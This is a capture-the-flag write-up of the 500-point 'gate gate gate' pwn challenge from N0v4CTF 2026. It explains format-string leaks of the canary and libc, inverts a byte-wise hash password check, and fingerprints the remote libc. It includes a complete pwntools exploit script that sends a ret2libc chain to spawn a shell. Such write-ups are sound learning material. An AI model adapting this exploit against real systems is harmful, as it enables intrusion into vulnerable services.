---
title: gate gate gate
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  Three gates: a format-string leak of the canary and PIE base, a puts GOT leak for libc, and a password check built from a byte-wise hash recipe keyed on those leaks. Beating gate 3 opens a stack overflow for ret2libc.
summary: N0v4CTF 2026 · format string leak, hash gate, ret2libc
solver: w6rst
points: 500
files:
  - chall
  - libc.so.6
  - ld-linux-x86-64.so.2
checksec:
  relro: Full
  canary: true
  nx: true
  pie: true
  rpath: none
  runpath: none
  fortify: false
---

## Challenge Analysis

`main` primes two globals and then calls the three gates in order:

```text
g_canary    = fs:0x28     -> 0x4058
g_libc_leak = GOT[puts]   -> 0x4060
gate1(); gate2(); gate3();
```

**Gate 1** reads 0x3f bytes into `rbp-0x50` and calls `printf(name)`. Two leaks are reachable:

```text
arg 15 -> stack canary (ends in 0x00)
arg 17 -> return address into main = PIE base + 0x1ab4 (main = 0x1a30)
```

**Gate 2** prints the `puts` GOT entry with `printf("Debug leak: %p", ...)`. With Full RELRO the entry is resolved at load time, so it is the real `puts` address.

**Gate 3** allows four attempts. Each attempt reads 0x3f bytes, strips the newline with `strcspn`, and calls `gate3_check`. On success it prints `Success!` and calls `vulnerable_function`; on failure it counts the attempt and sleeps.

## Vulnerability

There are two independent weaknesses.

*Gate 3's check is invertible.* `gate3_check` requires `strlen == 7`, derives a one-byte key, then:

```text
key      = derive_key_byte()
expected[i] = obfuscated_hash[i] ^ key
memcmp(hash_forward(input), expected, 7)
```

`derive_key_byte()` XORs the low two bytes of `g_canary` and the low two bytes of `g_libc_leak`:

```text
key = (canary & 0xff) ^ (canary >> 8 & 0xff)
    ^ (puts & 0xff)   ^ (puts >> 8 & 0xff)
```

`obfuscated_hash` is a copy of the 7-byte `pure_hash` at `0x20d1`:

```text
31 a0 15 9d ae 32 2d
```

`hash_forward` applies eight recipe steps **per byte, independently** (recipe at `0x4010`):

```text
(0,0x5a) (2,0x03) (1,0x11) (0,0x7f)
(3,0x05) (1,0x22) (2,0x01) (4,0xfb)
  xor      rol3     add11     xor7f
  ror5     add22    rol1      mod 0xfb
```

Because the steps are per-byte, each password byte can be brute-forced independently (256 tries). `mod 0xfb` is not injective, so the solver simply picks the printable candidate.

*Gate 3's success path overflows.* `vulnerable_function` does `read(0, rbp-0x50, 0x100)`, so the canary at `rbp-8` is at offset `0x48` and the return address at `0x58`.

One deployment detail matters: the shipped `libc.so.6` (`puts = 0x80e50`) is **not** the remote one. The live leak ends in `0xda0`, so `puts` offset is `0x87da0`; with base forced to a page boundary that is `0x...7000`. Fingerprinting `puts=da0` plus `__libc_start_main_ret=d90` on libc.rip identified `libc6_2.35-0ubuntu3.18_amd64` (`puts 0x80da0`, `system 0x50d00`), and `puts - 0x80da0` landed exactly on a page boundary, confirming it.

## Exploitation

1. Leak `%15$p` (canary) and stop at the first `Success`.
2. Parse the `Debug leak:` line for `puts`; compute `libc.address`.
3. Recompute `key` from the two low-byte pairs, invert the recipe with the brute force, and send the 7-byte password.
4. On `Success!`, send the ret2libc chain:

```text
padding(0x48) | canary | saved rbp | ret | pop rdi; ret
| "/bin/sh" | system
```

The bare `ret` handles 16-byte alignment for `system`. PIE is never needed: the chain uses libc gadgets only, which the `puts` leak already locates.

Run `python3 exploit.py <host> <port> REMOTE` (add `GDB` for a debugger session):

```python title="exploit.py"
import sys
from pwn import *

def start(argv=[], *a, **kw):
    if args.GDB:
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]), *a, **kw)
    else:
        return process([exe] + argv, *a, **kw)

gdbscript = '''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''.format(**locals())

exe = './x/chall'
elf = context.binary = ELF(exe, checksec=False)
libc = ELF('./libc_remote.so', checksec=False)   # libc6_2.35-0ubuntu3.18_amd64
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'info'   # 'debug' for packet tracing

def logleak(name, val):  log.success(name+' = %#x' % val)
def loglibc(): log.success('libc addr = %#x' % libc.address)
def logpie(): log.success('pie addr = %#x' % elf.address)
def sa(delim,data): return io.sendafter(delim,data)
def sla(delim,line): return io.sendlineafter(delim,line)
def sl(line): return io.sendline(line)


# ===========================================================
#                    EXPLOIT GOES HERE
# ===========================================================

OBF = [0x31, 0xA0, 0x15, 0x9D, 0xAE, 0x32, 0x2D]

rol8 = lambda x, n: ((x << n) | (x >> (8 - n))) & 0xFF
ror8 = lambda x, n: ((x >> n) | (x << (8 - n))) & 0xFF

def H(x):
    x ^= 0x5A
    x = rol8(x, 3)
    x = (x + 0x11) & 0xFF
    x ^= 0x7F
    x = ror8(x, 5)
    x = (x + 0x22) & 0xFF
    return rol8(x, 1) % 0xFB

def solve_password(key):
    pw = b""
    for t in OBF:
        cands = [b for b in range(1, 256) if b != 0x0A and H(b) == (t ^ key)]
        cands.sort(key=lambda b: (not (32 <= b < 127), b))
        pw += bytes([cands[0]])
    return pw

io = start()

sa(b'> ', b'%15$p')
canary = int(io.recvuntil(b'Success').split(b'Success')[0].strip(), 16)

io.recvuntil(b'Debug leak: ')
puts_addr = int(io.recvline().strip(), 16)
io.recvuntil(b'Success')
libc.address = puts_addr - libc.sym['puts']
logleak('canary', canary)
logleak('puts', puts_addr)
loglibc()
rop = ROP(libc)

key = ((canary & 0xFF) ^ ((canary >> 8) & 0xFF)) ^ ((puts_addr & 0xFF) ^ ((puts_addr >> 8) & 0xFF))
sa(b'> ', solve_password(key))
io.recvuntil(b'Success!')

payload = flat(
    b'A' * 0x48,
    p64(canary),
    p64(0x0),
    rop.find_gadget(['ret']).address,
    rop.find_gadget(['pop rdi', 'ret']).address,
    next(libc.search(b'/bin/sh')),
    libc.sym['system'],
)

sa(b'> ', payload)

#sl(b'cat flag.txt')

io.interactive()
```
